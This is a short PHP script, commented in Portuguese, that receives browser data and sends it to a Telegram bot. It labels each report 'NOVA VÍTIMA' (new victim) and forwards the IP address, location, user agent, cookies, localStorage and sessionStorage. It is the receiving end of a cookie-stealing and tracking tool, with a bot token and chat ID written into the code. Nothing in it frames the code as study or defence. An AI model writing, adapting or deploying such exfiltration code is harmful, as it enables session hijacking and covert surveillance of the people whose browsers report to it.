<?php
/* ========== CONFIGURAÇÃO ÚNICA ========== */
$botToken   = '8581938742:AAE7KS4AowJZLCnz7zhQod2u3UczoEZ6kFY';      // ex: 123456:ABC...
$chatId     = '8066729095';  // ex: 123456789
/* ========================================= */

$input  = json_decode(file_get_contents('php://input'), true);
if (!$input) exit;

$txt = "🕵️‍♂️ NOVA VÍTIMA\n"
     ."<b>IP:</b> {$input['ip']}\n"
     ."<b>Local:</b> {$input['loc']}\n"
     ."<b>UA:</b> {$input['ua']}\n"
     ."<b>Resolução:</b> {$input['res']}\n"
     ."<b>Idioma:</b> {$input['lang']}\n"
     ."<b>Fuso:</b> {$input['tz']}\n"
     ."<b>Referer:</b> {$input['ref']}\n"
     ."<b>Cookies:</b> <code>{$input['cookie']}</code>\n"
     ."<b>LocalStorage:</b> <code>{$input['ls']}</code>\n"
     ."<b>SessionStorage:</b> <code>{$input['ss']}</code>\n"
     ."<b>Data/Hora:</b> {$input['date']}";

$payload = http_build_query([
  'chat_id' => $chatId,
  'text'    => $txt,
  'parse_mode' => 'HTML'
]);

file_get_contents("https://api.telegram.org/bot{$botToken}/sendMessage?{$payload}");
?>
